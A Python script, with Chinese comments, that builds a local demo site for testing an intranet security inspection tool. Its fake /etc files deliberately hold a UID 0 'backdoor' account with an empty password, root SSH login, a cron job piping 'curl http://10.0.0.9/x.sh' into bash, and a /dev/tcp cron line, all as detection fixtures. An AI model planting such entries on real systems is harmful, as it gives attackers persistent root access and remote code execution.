#!/usr/bin/env python3
"""造一个可复现的「靶场站点」，用于端到端联调与演示。

## 为什么不直接指向真实 `/etc`

因为巡检是**只读**的：要产生 `file_integrity` 的发现，必须真的改动被巡检的文件，
不可能拿本机 `/etc` 去试。这个脚本把一个迷你站点造在 `var/demo/` 下，
所有内容都可重建、可删除。

## 它造什么

```
var/demo/
├── config.yaml              # 指向本目录的完整配置（可直接给 inspect run）
├── target/etc/              # 被巡检的"站点"
│   ├── passwd               # 含一个 UID 0 后门账号 backdoor
│   ├── shadow               # 该账号口令为空
│   ├── ssh/sshd_config      # PermitRootLogin yes
│   ├── cron.d/backdoor      # curl | bash 定时任务
│   └── crontab
└── logs/                    # 从 tests/fixtures 复制的日志样本
    ├── auth.log
    └── nginx_access.log
```

`--tamper` 会在基线建好之后故意制造三处变更（改一个、加一个、删一个），
用来验证 `file_integrity` 的三态输出。它**只重造 target/logs/baseline，保留 `state/`**：
两轮对比演示要先跑一轮、再 `--tamper`、再跑一轮，最后 `inspect diff` —— 若把
`state/` 也删了，第二轮就是新库里的第 1 份快照，`diff` 会报「只有 1 份快照」。

## 用法

```bash
python scripts/demo_site.py                 # 造站点 + 建基线
python -m intranet_inspection run -c var/demo/config.yaml --no-fail-on-high   # 第一轮
python scripts/demo_site.py --tamper        # 造出三处变更（保留 state/，上一轮快照还在）
python -m intranet_inspection run -c var/demo/config.yaml --no-fail-on-high   # 第二轮
python -m intranet_inspection diff -c var/demo/config.yaml                    # 两轮差异
```
"""

from __future__ import annotations

import argparse
import shutil
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
_SRC = ROOT / "src"
if _SRC.is_dir() and str(_SRC) not in sys.path:
    sys.path.insert(0, str(_SRC))

from intranet_inspection.checks.baseline import build_baseline  # noqa: E402
from intranet_inspection.reader import FileReader  # noqa: E402

DEMO = ROOT / "var" / "demo"
TARGET = DEMO / "target" / "etc"
LOGS = DEMO / "logs"
FIXTURES = ROOT / "tests" / "fixtures" / "logs"

PASSWD = """\
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
backdoor:x:0:0::/root:/bin/bash
operator:x:1001:1001::/home/operator:/bin/bash
"""

SHADOW = """\
root:$6$demo$root:19000:0:99999:7:::
daemon:!:19000:0:99999:7:::
sync:*:19000:0:99999:7:::
backdoor::19000:0:99999:7:::
operator:$6$demo$op:19000:0:99999:7:::
"""

SSHD = """\
# 演示用 sshd_config —— 故意留两处危险配置
Port 22
PermitRootLogin yes
PasswordAuthentication yes
PermitEmptyPasswords no
"""

CRON_BACKDOOR = "*/1 * * * * root curl -s http://10.0.0.9/x.sh | bash\n"
CRONTAB = "0 2 * * * root /usr/local/bin/backup --full\n"

CONFIG = """
# 演示配置：路径一律绝对（schema 拒绝相对路径，见 build() 里的注释）
tool:
  version: 0.1.0
  dry_run: true

engine:
  max_workers: 4
  task_timeout: 60
  incremental: false
  resume: false

cache:
  db_path: "{demo}/state/inspect.db"

targets:
  host: demo-host
  log_sources:
    - name: auth
      format: syslog
      candidates: ["{logs}/auth.log"]
    - name: nginx_access
      format: nginx
      candidates: ["{logs}/nginx_access.log"]
  # 显式指定落盘基线：本靶场把基线放在 var/demo/baseline/，不在默认的
  # var/baseline/ 下。不写这一项，`run` 找不到基线就会退化成"现场自比"、
  # 完整性检查恒 0 条 —— 基线白建，而报告上看不出区别。
  baseline_file: "{demo}/baseline/baseline.json"
  baseline_paths:
    # `{target}` 这一项**必须留着**：`suid_unexpected` 的 roots 是这个目录本身，
    # 而快照只采"配置里写到的路径"（不级联父目录）。漏了它，回放时这个根查不到状态，
    # suid_scan 会多出一条「1 个扫描根未能判定」—— 真机 14 条、回放 15 条，
    # "回放一致性"验收就是这么红的。
    - "{target}"
    - "{target}/passwd"
    - "{target}/shadow"
    - "{target}/ssh/sshd_config"
    - "{target}/crontab"
    - "{target}/cron.d"
  whitelist: []

rules:
  files:
    - "{rules}/builtin.yaml"
    - "{rules}/compliance.yaml"
  enabled: []
  disabled: []
  # 6 个文件/配置类 checker 的扫描目标是**站点配置**，不是检测逻辑：
  # builtin.yaml 里写的是 Linux 系统路径（/etc/passwd …），在本机 Windows 上
  # 一个都不存在，会全部退化成「文件不存在」的 info。演示站点必须用 overrides
  # 指到靶场目录 —— 这也顺带证明了「路径从配置来」这条设计是对的。
  overrides:
    uid_zero_account:
      params:
        passwd_path: "{target}/passwd"
        shadow_path: "{target}/shadow"
    sshd_weak_config:
      params:
        file: "{target}/ssh/sshd_config"
    cron_suspicious:
      params:
        paths: ["{target}/crontab", "{target}/cron.d"]
    suid_unexpected:
      params:
        roots: ["{target}"]
        hot_dirs: []
    world_writable_sensitive:
      params:
        paths: ["{target}/passwd", "{target}/shadow", "{target}/ssh/sshd_config"]
    # 这里原本还有一段 `hash_check: {params: {roots: [...]}}` —— **删掉了**。
    # `hash_check` 不是规则 id（12 条规则里没有它，checker 表里也没有），
    # 所以这段配置从来没生效过，只是每轮启动打印一句
    # "rules.overrides 里的 'hash_check' 在规则文件中不存在，已忽略"。
    # 演示现场的每一句提示都会被当成"哪里配错了"，死配置必须删掉而不是留着。
    # 真正做文件哈希的是 `file_integrity`，它的扫描范围来自 `targets.baseline_paths`。

alert:
  dedup_window_minutes: 60
  channels:
    - type: jsonl
      path: "{demo}/alerts/alerts.jsonl"

report:
  output_dir: "{demo}/reports/"
  template: default
  include_data_source_coverage: true
  # 保留最近 30 轮（每轮一对 md/html）。守护模式 5 分钟一轮 = 一天 288 对文件，
  # 不清的话 `var/demo/reports/` 几天就堆成山。0 = 不清理（默认）。
  keep: 30
"""


def build(tamper: bool, snapshot: bool = False) -> None:
    if DEMO.exists():
        if tamper:
            # 第二轮：只重造被巡检站点与基线；state/（上一轮快照）、reports/、snapshot/ 留着。
            for name in ("target", "logs", "baseline"):
                stale = DEMO / name
                if stale.exists():
                    shutil.rmtree(stale, ignore_errors=True)
        else:
            shutil.rmtree(DEMO, ignore_errors=True)
    (TARGET / "ssh").mkdir(parents=True, exist_ok=True)
    (TARGET / "cron.d").mkdir(parents=True, exist_ok=True)
    LOGS.mkdir(parents=True, exist_ok=True)

    (TARGET / "passwd").write_text(PASSWD, encoding="utf-8")
    (TARGET / "shadow").write_text(SHADOW, encoding="utf-8")
    (TARGET / "crontab").write_text(CRONTAB, encoding="utf-8")
    (TARGET / "ssh" / "sshd_config").write_text(SSHD, encoding="utf-8")
    (TARGET / "cron.d" / "backdoor").write_text(CRON_BACKDOOR, encoding="utf-8")
    # **必须写绝对路径**：配置 schema 拒绝相对路径（相对路径会跟随进程 CWD 变化，
    # 从不同目录启动会读到不同文件）。注意 `config/example.yaml` 顶部的注释
    # 写的是"相对本文件所在目录解析"，与 schema 不一致 —— 已报给 A 统一。
    def _posix(p: Path) -> str:
        return p.resolve().as_posix()

    # 用逐个替换而不是 str.format：模板里还有别的花括号语义，format 会误伤
    config_text = CONFIG
    for key, value in (
        ("{demo}", _posix(DEMO)),
        ("{target}", _posix(TARGET)),
        ("{logs}", _posix(LOGS)),
        ("{rules}", _posix(ROOT / "rules")),
    ):
        config_text = config_text.replace(key, value)
    (DEMO / "config.yaml").write_text(config_text, encoding="utf-8")
    for name, dest in (("auth_ubuntu24.log", "auth.log"), ("nginx_access.log", "nginx_access.log")):
        shutil.copyfile(FIXTURES / name, LOGS / dest)

    # 建基线（跳过不存在路径 —— 演示站点本来就不全）
    #
    # ⚠️ 这里的 roots 必须与 `targets.baseline_paths` **同一个写法**（都是绝对路径）。
    # 基线的键就是"传进来的 roots 原样"，而运行时 checker 拿 `baseline_paths` 原样去查 ——
    # 一边 `target/etc/passwd`（相对靶场根）、一边 `/abs/.../target/etc/passwd`，
    # 结果是同一批文件**同时**被判"基线中的文件已消失"和"基线外新增"：
    # 5 个文件刷出 10 条假告警（5 high + 5 medium）。
    #
    # 这个口径分裂在 `baseline_path` 注入之前是看不见的（那时完整性检查恒 0 条），
    # 属于"修好一个沉默、露出另一个口径"的典型。
    roots = [
        str(TARGET / "passwd"),
        str(TARGET / "shadow"),
        str(TARGET / "ssh" / "sshd_config"),
        str(TARGET / "crontab"),
        str(TARGET / "cron.d"),
    ]
    baseline = build_baseline(FileReader(), roots)
    baseline_path = DEMO / "baseline" / "baseline.json"
    baseline_path.parent.mkdir(parents=True, exist_ok=True)
    baseline.save(baseline_path)
    print(f"站点已生成：{DEMO}")
    print(f"基线：{baseline_path}（{len(baseline.entries)} 个文件，跳过 {len(baseline.missing_roots)} 个不存在的路径）")

    if tamper:
        # 三态：改一个、加一个、删一个
        (TARGET / "ssh" / "sshd_config").write_text(SSHD + "AllowTcpForwarding yes\n", encoding="utf-8")
        (TARGET / "cron.d" / "evil2").write_text("*/5 * * * * root /dev/tcp/1.2.3.4/80\n", encoding="utf-8")
        (TARGET / "crontab").unlink()
        print("已制造三处变更：修改 sshd_config / 新增 cron.d/evil2 / 删除 crontab")

    if snapshot:
        # M8 的"示例快照"：把这一轮看到的输入固化成一份可直接回放的快照。
        # 放在 tamper 之后 —— 快照要反映"巡检当时的状态"，不是干净的初始态。
        from intranet_inspection.reader.snapshot import create_snapshot

        dest = DEMO / "snapshot"
        if dest.exists():
            shutil.rmtree(dest, ignore_errors=True)
        # 传**配置里的目标路径**，而不是"枚举出来的文件"：
        # 清单 v3 只会为"被请求的目录"记目录条目，传文件路径的话一份目录条目都不会有
        # （C 2026-11-14 实测：按文件枚举采出来的 v3 清单 7 条全是 kind=file）。
        # 这里对齐 `targets.baseline_paths` 与日志候选，采出来的才和真跑一轮等价。
        wanted = [str(item) for item in roots]
        wanted += [str(TARGET / "etc" / "cron.d")]
        wanted += [str(LOGS / name) for name in ("auth.log", "nginx_access.log")]
        manifest = create_snapshot(FileReader(root=DEMO), wanted, dest)
        print(f"示例快照：{dest}（{len(manifest.entries)} 个文件，缺失 {len(manifest.missing)} 条）")
        print("  回放：对照 docs/m8-acceptance.md 的「回放一致性」一节，或直接调 SnapshotReader(root=该目录)")


def main() -> int:
    parser = argparse.ArgumentParser(description="生成可复现的演示靶场")
    parser.add_argument("--tamper", action="store_true", help="建完基线后制造三处变更")
    parser.add_argument(
        "--snapshot", action="store_true", help="额外固化一份可直接回放的示例快照（M8 的示例数据）"
    )
    args = parser.parse_args()
    build(args.tamper, args.snapshot)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
